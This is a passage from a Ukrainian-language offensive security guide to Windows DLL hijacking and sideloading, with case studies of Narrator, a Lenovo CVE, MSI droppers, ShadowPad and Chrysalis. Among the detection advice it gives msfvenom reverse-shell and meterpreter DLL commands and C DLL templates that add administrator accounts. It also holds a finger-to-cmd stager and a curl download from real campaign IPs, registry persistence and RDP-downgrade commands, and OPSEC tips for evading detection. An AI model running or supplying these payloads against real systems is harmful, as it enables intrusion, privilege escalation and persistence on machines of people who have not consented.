- **`<publisherPolicy apply="no"/>`** запобігає перенаправленню на новіші збірки відповідно до політики видавця.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** робить вибір середовища виконання більш передбачуваним.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** особливо цікавий тим, що **CLR вимикає власну видимість через ETW** за допомогою конфігурації, замість того щоб імплант змінював `EtwEventWrite` у пам’яті.

Операційна схема, помічена в нещодавніх кампаніях:
- Етап 1 розміщує `setup.exe`, `setup.exe.config` і локальні збірки.
- Етап 2 копіює їх у каталог **оновлень у AppData**, який виглядає правдоподібно, перейменовує виконуваний файл на щось на кшталт `update.exe` і повторно запускає його через **заплановане завдання**.
- Етап 3 перевіряє контекст виконання (наприклад, чи є очікуваним батьківським процесом `svchost.exe` від Task Scheduler), перш ніж завантажити остаточну DLL RAT або її експортовану функцію.

Ідеї для виявлення:
- Підписані або іншим чином легітимні **виконувані файли .NET**, що працюють поряд із підозрілими файлами **`.config`** у каталогах, доступних користувачеві для запису.
- Файли `.config`, що містять **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** або **`etwEnable enabled="false"`**.
- Заплановані завдання, які повторно запускають перейменовані двійкові файли оновлення з **`%LOCALAPPDATA%`** або каталогів `\bin\update\`, що належать певним застосункам.
- Ланцюжки батьківських і дочірніх процесів, у яких заплановане завдання запускає довірений .NET-процес, який одразу завантажує збірки сторонніх постачальників зі свого каталогу.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Винятки з порядку пошуку DLL у документації Windows

У документації Windows зазначено певні винятки зі стандартного порядку пошуку DLL:

- Коли система натрапляє на **DLL з такою самою назвою, як у вже завантаженої в пам’ять**, вона пропускає звичайний пошук. Натомість система перевіряє перенаправлення та маніфест, а потім за замовчуванням використовує DLL, уже завантажену в пам’ять. **У цьому випадку система не виконує пошук DLL**.
- Якщо DLL визначено як **відому DLL** для поточної версії Windows, система використовує свою версію цієї відомої DLL разом з усіма залежними від неї DLL, **не виконуючи пошук**. Ключ реєстру **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** містить список таких відомих DLL.
- Якщо **DLL має залежності**, пошук залежних DLL виконується так, ніби їх указано лише за **назвами модулів**, незалежно від того, чи було початкову DLL визначено за повним шляхом.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Підвищення привілеїв

**Вимоги**:

- Визначити процес, який працює або працюватиме з **іншими привілеями** (горизонтальне або латеральне переміщення) і в якого **бракує DLL**.
- Переконайтеся, що **доступ на запис** є до будь-якого **каталогу**, у якому **DLL** буде **шукатися**. Це може бути каталог виконуваного файлу або каталог у системному шляху.

За замовчуванням ці передумови трапляються рідко: виконуваним файлам із підвищеними привілеями зазвичай не бракує залежних DLL, а звичайні користувачі зазвичай не можуть записувати дані в каталоги системного шляху пошуку. У неправильно налаштованих середовищах обидві умови все ж можуть виконуватися.\
Якщо вимоги виконано, перегляньте проєкт [UACME](https://github.com/hfiref0x/UACME). Хоча його головна мета — обхід UAC, він містить PoC для DLL-hijacking на певних версіях Windows, які часто можна адаптувати до знайденого вами каталогу з доступом на запис.

Зверніть увагу, що **перевірити свої дозволи в каталозі** можна так:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

І **перевірте права доступу до всіх папок у PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Також можна перевірити імпорти виконуваного файлу та експорти DLL за допомогою:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Повний посібник про те, як **використати DLL Hijacking для підвищення привілеїв** за наявності дозволу на запис до **папки системного шляху**, дивіться тут:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Автоматизовані інструменти

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)перевірить, чи маєте ви дозвіл на запис до будь-якої папки в системному PATH.\
Інші корисні автоматизовані інструменти для виявлення цієї вразливості — **функції PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ і _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Приклад

Якщо ви знайдете сценарій, який можна експлуатувати, одна з найважливіших умов успішної експлуатації — **створити DLL, яка експортує щонайменше всі функції, що їх виконуваний файл імпортуватиме з неї**. Водночас зауважте, що DLL Hijacking стане в пригоді для [підвищення привілеїв із середнього до високого рівня цілісності **(в обхід UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) або з[ **високого рівня цілісності до SYSTEM**](../index.html#from-high-integrity-to-system)**.** Приклад того, **як створити придатну DLL**, ви знайдете в цьому дослідженні DLL hijacking, присвяченому використанню DLL hijacking для виконання коду: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Крім того, у **наступному розділ**і ви знайдете кілька **базових прикладів коду DLL**, які можуть стати в пригоді як **шаблони** або для створення **DLL з експортованими функціями, які не є обов’язковими**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Створення та компіляція DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Проксіювання DLL**

По суті, **DLL-проксі** — це DLL, здатна **виконувати ваш шкідливий код під час завантаження**, але водночас **надавати функції** та **працювати** так, **як очікується**, **передаючи всі виклики справжній бібліотеці**.

За допомогою інструмента [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) або [**Spartacus**](https://github.com/Accenture/Spartacus) ви можете **вказати виконуваний файл і вибрати бібліотеку**, яку хочете проксіювати, та **згенерувати проксійовану DLL** або **вказати DLL** і **згенерувати проксійовану DLL**.

### **Meterpreter**

**Отримати зворотну оболонку (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Отримайте meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Створіть користувача (x86, я не знайшов версії для x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Власна DLL

У багатьох випадках DLL, яку ви компілюєте, має **експортувати кожну функцію, яку імпортує процес-жертва**. Якщо необхідний експорт відсутній, виконуваний файл не зможе його знайти, і експлойт не спрацює.

<details>
<summary>Шаблон DLL мовою C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Приклад DLL на C++ зі створенням користувача</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Альтернативна DLL на C із точкою входу потоку</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT з ініціалізацією, що запускається викликом експорту

Самодостатню **спільну бібліотеку .NET NativeAOT** можна використати як підкладену нативну DLL без явної реалізації `DllMain`. Експортуйте статичні методи C# за допомогою `[UnmanagedCallersOnly(EntryPoint = "...")]`; коли нативний хост викликає одну з цих точок входу, згенерованих компілятором, NativeAOT ініціалізує модуль, а метод `[ModuleInitializer]` виконується перед тілом експортованого методу C#. Для роботи отриманого файлу не потрібне окремо встановлене середовище виконання .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL усе одно потрібні **імена експортованих функцій і сигнатури, сумісні з ABI**, які фактично викликає вибраний хост. Мінімальних заглушок може вистачити, щоб запустити ініціалізацію, але відсутність експортованих функцій може перешкодити завантаженню, а неправильна сигнатура — порушити виклик. Перелічіть імпортовані хостом функції та перевірте результат за допомогою `dumpbin /exports payload.dll`, перш ніж перейменувати отриманий файл відповідно до назви залежності, яку очікує хост.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Мінімальна DLL NativeAOT з експортованою функцією</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Налаштуйте проєкт як самодостатню нативну динамічну бібліотеку Windows:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Розмістіть перейменовану DLL поруч зі скопійованим вразливим виконуваним файлом і запустіть програму-хост через шлях виконання коду, який викликає сумісну експортовану функцію. Такий підхід з ініціалізатором дає змогу не виконувати складну роботу безпосередньо в `DllMain`, але передумови sideloading залишаються незмінними: завантажувач має знаходити залежність за іменем, вибирати каталог застосунку й не знаходити її раніше через KnownDLLs, уже завантажений модуль, перенаправлення SxS або обмежувальні прапорці `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Традиційні нативні шаблони наведено в розділі [Payload-и на C для Windows](../windows-c-payloads.md). Перший етап, завантажений через sideloading, може згодом виконати [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), але це окрема техніка ін’єкції, а не частина визначення шляху до DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Виявлення: завантаження бібліотек, що маскуються під DLL

Elastic Defend 9.5.0 доповнює подію завантаження бібліотеки полем `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`, якщо завантажений файл не підписаний Microsoft, а його ім’я збігається з іменем у кешованому Elastic переліку DLL Windows або системних DLL. Завдяки цьому аналіз переліку імен файлів, системного розташування та підпису виконується сенсором на кінцевому пристрої; отже, базовий запит EQL можна скоротити до такого вигляду:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Розглядайте це збагачення даних як важливу зачіпку для подальшого розслідування, а не як доказ саме по собі. Впевненість зростає, коли підписана хостова програма завантажує DLL із власного каталогу, **доступного користувачу для запису**, DLL не підписана або не є довіреною, а `dll.Ext.relative_file_creation_time` показує, що її створили незадовго до завантаження. Обмежуйте винятки точним поєднанням видавця, хостового процесу та шляху встановлення; не виключайте з перевірки всі DLL із назвою, що збігається, оскільки легітимні інсталятори й застосунки можуть постачати власні бібліотеки з назвами, схожими на системні.<sup>[[26]](#references)</sup>

На сенсорах без такого збагачення даних наближено виявляйте цю поведінку, зіставляючи назву DLL, що збігається, із завантаженням із несистемного шляху, відсутнім або недовіреним підписом Microsoft і коротким проміжком між створенням файлу та його завантаженням. Для цього потрібні актуальний перелік назв DLL і вузько визначені винятки для `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` та інших затверджених шляхів розгортання.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Приклад атаки: підміна локалізаційної DLL OneCore TTS у Narrator (спеціальні можливості/допоміжні технології)

Windows Narrator.exe під час запуску досі перевіряє наявність передбачуваної локалізаційної DLL для певної мови, яку можна підмінити для виконання довільного коду та закріплення в системі.<sup>[[7]](#references)</sup>

Ключові факти
- Шлях, за яким перевіряється наявність DLL (поточні збірки): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Застарілий шлях (старіші збірки): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Якщо за шляхом OneCore існує контрольована зловмисником DLL, доступна йому для запису, вона завантажується та виконується `DllMain(DLL_PROCESS_ATTACH)`. Експортовані функції не потрібні.

Виявлення за допомогою Procmon
- Фільтр: `Process Name is Narrator.exe` і `Operation is Load Image` або `CreateFile`.
- Запустіть Narrator і спостерігайте за спробою завантаження за наведеним вище шляхом.

Мінімальна DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Тиша для OPSEC
- Наївний DLL hijacking видасть себе звуком або помітними елементами інтерфейсу. Щоб діяти непомітно, під час приєднання перелічіть потоки Narrator, відкрийте головний потік (`OpenThread(THREAD_SUSPEND_RESUME)`) і призупиніть його за допомогою `SuspendThread`; продовжуйте роботу у власному потоці. Повний код дивіться в PoC.<sup>[[8]](#references)</sup>

Запуск і закріплення через конфігурацію спеціальних можливостей
- Контекст користувача (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Після цього запуск Narrator завантажує підкладену DLL. На захищеному робочому столі (екрані входу) натисніть CTRL+WIN+ENTER, щоб запустити Narrator; ваша DLL виконається від імені SYSTEM на захищеному робочому столі.

Виконання від імені SYSTEM, ініційоване через RDP (латеральне переміщення)
- Дозвольте класичний рівень безпеки RDP: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Підключіться до хоста через RDP і на екрані входу натисніть CTRL+WIN+ENTER, щоб запустити Narrator; ваша DLL виконається від імені SYSTEM на захищеному робочому столі.
- Виконання припиняється, коли сеанс RDP закривається, — негайно виконайте ін’єкцію або міграцію.

Принесіть власний засіб спеціальних можливостей (BYOA)
- Ви можете скопіювати запис реєстру вбудованого засобу спеціальних можливостей (AT), наприклад CursorIndicator, змінити його так, щоб він указував на довільний виконуваний файл або DLL, імпортувати його, а потім установити `configuration` на назву цього AT. Це дає змогу опосередковано виконувати довільний код через механізм спеціальних можливостей.

Примітки
- Для запису в `%windir%\System32` і зміни значень HKLM потрібні права адміністратора.
- Уся логіка payload може міститися в `DLL_PROCESS_ATTACH`; експортовані функції не потрібні.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Приклад експлуатації: CVE-2025-1729 — підвищення привілеїв за допомогою TPQMAssistant.exe

Цей приклад демонструє **Phantom DLL Hijacking** у TrackPoint Quick Menu від Lenovo (`TPQMAssistant.exe`), зареєстрований як **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Деталі вразливості

- **Компонент**: `TPQMAssistant.exe`, розташований у `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Заплановане завдання**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` виконується щодня о 9:30 ранку в контексті користувача, який увійшов у систему.
- **Права доступу до каталогу**: запис дозволено `CREATOR OWNER`, що дає локальним користувачам змогу розміщувати довільні файли.
- **Поведінка пошуку DLL**: спочатку намагається завантажити `hostfxr.dll` зі свого робочого каталогу та, якщо файл відсутній, записує в журнал "NAME NOT FOUND". Це вказує на пріоритет пошуку в локальному каталозі.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Реалізація експлойту

Атакувальник може розмістити шкідливу DLL-заглушку `hostfxr.dll` у тому самому каталозі, скориставшись відсутністю DLL, щоб виконати код у контексті користувача:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Послідовність атаки

1. Від імені звичайного користувача помістіть `hostfxr.dll` у `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Дочекайтеся запуску запланованого завдання о 9:30 від імені поточного користувача.
3. Якщо під час виконання завдання в систему ввійшов адміністратор, шкідлива DLL запуститься в сеансі адміністратора із середнім рівнем цілісності.
4. Поєднайте стандартні методи обходу UAC, щоб підвищити привілеї із середнього рівня цілісності до привілеїв SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Приклад атаки: дропер через MSI CustomAction + завантаження сторонньої DLL через підписаний хост (wsc_proxy.exe)

Зловмисники часто поєднують дропери на основі MSI із завантаженням сторонніх DLL, щоб виконувати корисне навантаження в довіреному підписаному процесі.<sup>[[10]](#references)</sup>

Огляд ланцюжка
- Користувач завантажує MSI. Під час встановлення через графічний інтерфейс непомітно запускається CustomAction (наприклад, LaunchApplication або дія VBScript), яка відновлює наступний етап із вбудованих ресурсів.
- Дропер записує легітимний підписаний EXE і шкідливу DLL до одного каталогу (приклад пари: підписаний Avast wsc_proxy.exe + контрольований зловмисником wsc.dll).
- Коли запускається підписаний EXE, через порядок пошуку DLL у Windows спочатку завантажується wsc.dll із робочого каталогу, що призводить до виконання коду зловмисника в підписаному процесі (ATT&CK T1574.001).

Аналіз MSI (на що звертати увагу)
- Таблиця CustomAction:
  - Шукайте записи, що запускають виконувані файли або VBScript. Приклад підозрілої поведінки: LaunchApplication запускає вбудований файл у фоновому режимі.
  - В Orca (Microsoft Orca.exe) перевірте таблиці CustomAction, InstallExecuteSequence і Binary.
- Вбудоване або розділене на частини корисне навантаження в MSI CAB:
  - Адміністративне розпакування: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Або скористайтеся lessmsi: lessmsi x package.msi C:\out
  - Шукайте кілька невеликих фрагментів, які CustomAction на VBScript об’єднує та розшифровує. Типова послідовність:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Практичне бічне завантаження за допомогою wsc_proxy.exe
- Розмістіть ці два файли в одній папці:
  - wsc_proxy.exe: легітимний підписаний виконуваний файл Avast. Процес намагається завантажити wsc.dll за назвою зі свого каталогу.
  - wsc.dll: DLL зловмисника. Якщо певні експортовані функції не потрібні, може вистачити DllMain; інакше створіть проксі-DLL і перенаправте необхідні експортовані функції до справжньої бібліотеки, одночасно виконуючи корисне навантаження в DllMain.
- Створіть DLL із мінімальним корисним навантаженням:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Якщо потрібно експортувати функції, скористайтеся проксі-фреймворком (наприклад, DLLirant/Spartacus), щоб створити DLL, яка перенаправляє виклики й водночас виконує ваш payload.

- Цей прийом залежить від того, як хостовий бінарний файл визначає ім’я DLL. Якщо хост використовує абсолютні шляхи або прапорці безпечного завантаження (наприклад, LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), перехоплення завантаження DLL може не вдатися.
- KnownDLLs, SxS і перенаправлені експортовані функції можуть впливати на пріоритет завантаження, тому їх потрібно враховувати під час вибору хостового бінарного файлу та набору експортованих функцій.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Підписані тріади та зашифровані payload-и (приклад ShadowPad)

Check Point описала, як Ink Dragon розгортає ShadowPad за допомогою **тріади з трьох файлів**, щоб замаскуватися під легітимне програмне забезпечення й водночас зберігати основний payload на диску в зашифрованому вигляді:<sup>[[12]](#references)</sup>

1. **Підписаний хостовий EXE** – зловмисники використовують файли виробників, зокрема AMD, Realtek або NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Вони перейменовують виконуваний файл так, щоб він виглядав як бінарний файл Windows (наприклад, `conhost.exe`), але підпис Authenticode залишається чинним.
2. **Шкідлива DLL-завантажувач** – її розміщують поруч із EXE під очікуваним ім’ям (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Зазвичай це бінарний файл MFC, обфускований за допомогою фреймворку ScatterBrain; його єдине завдання — знайти зашифрований blob, розшифрувати його та завантажити ShadowPad у пам’ять методом рефлективного мапування.
3. **Зашифрований blob із payload-ом** – його часто зберігають як `<name>.tmp` у тому самому каталозі. Після мапування розшифрованого payload-а в пам’ять завантажувач видаляє TMP-файл, щоб знищити криміналістичні докази.

Особливості тактики:

* Перейменування підписаного EXE (зі збереженням початкового `OriginalFileName` у заголовку PE) дає змогу видати його за бінарний файл Windows, не втративши підпис виробника. Тому наслідуйте звичку Ink Dragon розміщувати файли, що виглядають як `conhost.exe`, але насправді є утилітами AMD/NVIDIA.
* Оскільки виконуваний файл залишається довіреним, для обходу більшості засобів контролю дозволених програм достатньо розмістити вашу шкідливу DLL поруч із ним. Зосередьтеся на налаштуванні DLL-завантажувача; підписаний батьківський файл зазвичай можна запускати без змін.
* Дешифратор ShadowPad очікує, що TMP-blob міститиметься поруч із завантажувачем і буде доступний для запису, щоб після мапування можна було занулити файл. Залишайте каталог доступним для запису, доки payload не завантажиться; щойно він опиниться в пам’яті, TMP-файл можна безпечно видалити з міркувань OPSEC.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS-стейджер і ланцюг завантаження DLL через поетапно доставлений архів (finger → tar/curl → WMI)

Оператори поєднують завантаження сторонньої DLL із LOLBAS, щоб єдиним спеціально створеним артефактом на диску була шкідлива DLL поруч із довіреним EXE:<sup>[[1]](#references)</sup>

- **Завантажувач віддалених команд (Finger):** прихований PowerShell запускає `cmd.exe /c`, отримує команди із сервера Finger і передає їх через канал до `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` отримує текст через TCP/79; `| cmd` виконує відповідь сервера, що дає операторам змогу змінювати другий етап на стороні сервера.

- **Вбудоване завантаження та розпакування:** Завантажте архів із безпечною на вигляд назвою розширення, розпакуйте його й розмістіть цільовий файл для sideloading разом із DLL у папці з випадковою назвою в `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` приховує індикатор перебігу завантаження та переходить за перенаправленнями; `tar -xf` використовує вбудований у Windows tar.

- **Запуск через WMI/CIM:** Запустіть EXE через WMI, щоб телеметрія показала процес, створений через CIM, під час завантаження ним DLL, розташованої поруч:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Працює з бінарними файлами, які віддають перевагу локальним DLL (наприклад, `intelbq.exe`, `nearby_share.exe`); payload (наприклад, Remcos) виконується під довіреним ім’ям.

- **Виявлення:** Створюйте сповіщення про запуск `forfiles`, коли `/p`, `/m` і `/c` з’являються разом; поза адміністративними скриптами це трапляється рідко.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Розбір випадку: NSIS-дропер і завантаження DLL через Bitdefender Submission Wizard (Chrysalis)

Під час нещодавнього проникнення Lotus Blossom зловмисники використали довірений ланцюжок оновлення, щоб доставити запакований за допомогою NSIS дропер, який підготував завантаження сторонньої DLL і payload, що повністю виконуються в пам’яті.<sup>[[13]](#references)</sup>

Послідовність дій
- `update.exe` (NSIS) створює `%AppData%\Bluetooth`, позначає його як **HIDDEN**, записує перейменований `BluetoothService.exe` від Bitdefender Submission Wizard, шкідливий `log.dll` і зашифрований файл `BluetoothService`, а потім запускає EXE.
- EXE імпортує `log.dll` і викликає `LogInit`/`LogWrite`. `LogInit` завантажує файл у пам’ять за допомогою mmap; `LogWrite` розшифровує його власним потоком на основі LCG (константи **0x19660D** / **0x3C6EF35F**, ключовий матеріал отримано з попереднього хешу), перезаписує буфер відкритим шелкодом, звільняє тимчасові ресурси та передає йому керування.
- Щоб не використовувати IAT, завантажувач визначає адреси API, хешуючи імена експортованих функцій за допомогою **основи FNV-1a 0x811C9DC5 + простого числа 0x1000193**, після чого застосовує перемішування в стилі Murmur (**0x85EBCA6B**) і порівнює результат із цільовими хешами з доданою сіллю.

Основний шелкод (Chrysalis)
- Розшифровує основний модуль, подібний до PE, виконуючи п’ять проходів із повторюваними операціями додавання/XOR/віднімання з ключем `gQ2JR&9;`, а потім динамічно завантажує `Kernel32.dll` → `GetProcAddress`, щоб завершити визначення адрес імпортованих функцій.
- Відновлює рядки імен DLL під час виконання за допомогою побайтових перетворень із циклічним зсувом бітів і XOR, після чого завантажує `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Використовує другий механізм визначення адрес, який обходить **PEB → InMemoryOrderModuleList**, обробляє кожну таблицю експорту блоками по 4 байти з перемішуванням у стилі Murmur і звертається до `GetProcAddress` лише тоді, коли хеш не знайдено.

Вбудована конфігурація та C2
- Конфігурація міститься у створеному файлі `BluetoothService` за **зміщенням 0x30808** (розмір **0x980**) і розшифровується за допомогою RC4 із ключем `qwhvb^435h&*7`, відкриваючи URL C2 і User-Agent.
- Повідомлення-маяки формують профіль хоста з полями, розділеними крапками, додають на початку тег `4Q`, а потім шифрують його за допомогою RC4 із ключем `vAuig34%^325hGV` перед викликом `HttpSendRequestA` через HTTPS. Відповіді розшифровуються за допомогою RC4 і обробляються відповідно до тегу (`4T` — оболонка, `4V` — запуск процесу, `4W/4X` — запис файлу, `4Y` — читання/ексфільтрація, `4\\` — видалення, `4` — перелік дисків/файлів і випадки передавання частинами).
- Режим виконання визначається аргументами командного рядка: без аргументів = встановлення механізму закріплення (служба/ключ Run), що вказує на `-i`; `-i` повторно запускає власний процес із `-k`; `-k` пропускає встановлення та запускає payload.

Виявлений альтернативний завантажувач
- Під час того самого проникнення було записано Tiny C Compiler і виконано `svchost.exe -nostdlib -run conf.c` із `C:\ProgramData\USOShared\`, поруч із яким містився `libtcc.dll`. Наданий зловмисником вихідний код C містив шелкод, який компілювався й виконувався в пам’яті без запису PE на диск. Відтворіть це за допомогою:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Цей етап компіляції та запуску на основі TCC імпортував `Wininet.dll` під час виконання й завантажував шелкод другого етапу із жорстко заданої URL-адреси, створюючи гнучкий завантажувач, що маскується під запуск компілятора.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Підвантаження DLL через підписаний хост із проксуванням експортованих функцій і утриманням потоку хоста

